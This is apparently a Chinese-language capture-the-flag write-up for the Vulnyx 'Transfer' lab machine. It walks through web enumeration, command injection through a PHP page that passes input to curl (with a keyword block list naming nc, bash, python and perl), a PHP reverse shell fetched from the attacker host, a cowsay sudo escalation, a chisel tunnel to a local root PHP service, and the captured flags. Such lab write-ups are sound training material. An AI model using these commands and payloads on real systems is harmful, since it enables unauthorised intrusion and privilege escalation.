---
date: 2024-11-22T19:00:49+08:00
title : 'Vulnyx-Transfer'
categories:
  - Target Machine
tags:
  - vulnyx
---

nmap扫描后我们可以知道无论是ipv4还是ipv6都只有80端口开放

```text
$ gobuster dir -u http://192.168.24.35/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html
/index.php            (Status: 200) [Size: 10700]
/viewuploads          (Status: 301) [Size: 320] [--> http://192.168.24.35/viewuploads/]
```

可以看到，这里头部有一个cookie很有趣，我们尝试base64解码，后发现base64解码结果是乱码

```text
$ echo "MRXW2YLJNY6XGZLDOVZGK5DSMFXHGZTFOIXG46LY" | base32 -d
domain=securetransfer.nyx

$ cat /etc/hosts
192.168.24.35   securetransfer.nyx

$ wfuzz -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u securetransfer.nyx -H 'Host: FUZZ.securetransfer.nyx' --hh 10700
000001809:   200        23 L     41 W       417 Ch      "intranet2"

$ cat /etc/hosts
192.168.24.35   securetransfer.nyx
192.168.24.35   intranet2.securetransfer.nyx


root:x:0:0:root:/root:/bin/bash
tom:x:1000:1000:tom,,,:/home/tom:/bin/bash
```

看一下 file:///var/www/intranet/index.php

```text
"; $userurl=$_POST['formurl']; $naughtyurl=0; $disallowed=array('%','!','|',';','python','nc','perl','bash','&','#','{','}','[',']'); foreach($disallowed as $naughty){ if(strpos($userurl,$naughty) !==false){ echo $naughty.' Error, Extension Denied: '; $naughtyurl=1; } } if($naughtyurl==0){ echo shell_exec("curl ".$userurl." 2>&1"); } } ?>
```

本地放一个1.php的反弹php

访问 http://192.168.24.55/1.php -o 1.php

```text
$ curl http://intranet2.securetransfer.nyx/1.php
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.24.55] from (UNKNOWN) [192.168.24.35] 37218
Linux transfer 4.19.0-14-amd64 #1 SMP Debian 4.19.171-2 (2021-01-30) x86_64 GNU/Linux
 12:46:20 up 46 min,  0 users,  load average: 0.00, 0.02, 0.34
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$
```

成功获得shell

```text
www-data@transfer:/tmp$ echo 'exec "/bin/sh";' > a
www-data@transfer:/tmp$ sudo -u tom /usr/games/cowsay -f /tmp/a x
$ id
uid=1000(tom) gid=1000(tom) groups=1000(tom)

tom@transfer:~$ cat user.txt
806f06c84d90fbd5c0e08b2b3f108ec7

tom@transfer:~$ ps -ef
root       337   328  0 13:16 ?        00:00:00 /bin/sh -c php -S 127.0.0.1:8888
root       355   337  0 13:16 ?        00:00:00 php -S 127.0.0.1:8888 -t /dev/shm

tom@transfer:/dev/shm$ wget http://192.168.24.55/ok.php
--2024-11-25 13:59:02--  http://192.168.24.55/ok.php
Connecting to 192.168.24.55:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 11690 (11K) [application/octet-stream]
Saving to: ‘ok.php’

ok.php              100%[===================>]  11.42K  --.-KB/s    in 0.001s

2024-11-25 13:59:02 (10.2 MB/s) - ‘ok.php’ saved [11690/11690]

$ chisel server --port 4321 --reverse
2024/11/25 07:34:11 server: Reverse tunnelling enabled
2024/11/25 07:34:11 server: Fingerprint 6ZWGqAQyZ58arbD1pzajUOZTsm2Tsycl6IZ1ap7QcEk=
2024/11/25 07:34:11 server: Listening on http://0.0.0.0:4321

tom@transfer:~$ ./chisel client 192.168.24.55:4321 R:4444:127.0.0.1:8888
2024/11/25 13:37:40 client: Connecting to ws://192.168.24.55:4321
2024/11/25 13:37:40 client: Connected (Latency 1.33084ms)

$ chisel server --port 4321 --reverse
2024/11/25 07:37:40 server: session#1: Client version (1.10.1) differs from server version (1.10.1-0kali1)
2024/11/25 07:37:40 server: session#1: tun: proxy#R:8888=>4444: Listening
```

访问 http://127.0.0.1:4444/ok.php

```text
root@transfer:/dev/shm# id
uid=0(root) gid=0(root) grupos=0(root)

root@transfer:~# cat root.txt
cat root.txt
1de1a028252e2e37fa86d3336a160adf
```

原页链接（显示文字与地址不同）

```text
file://var/www/intranet/index.php
```
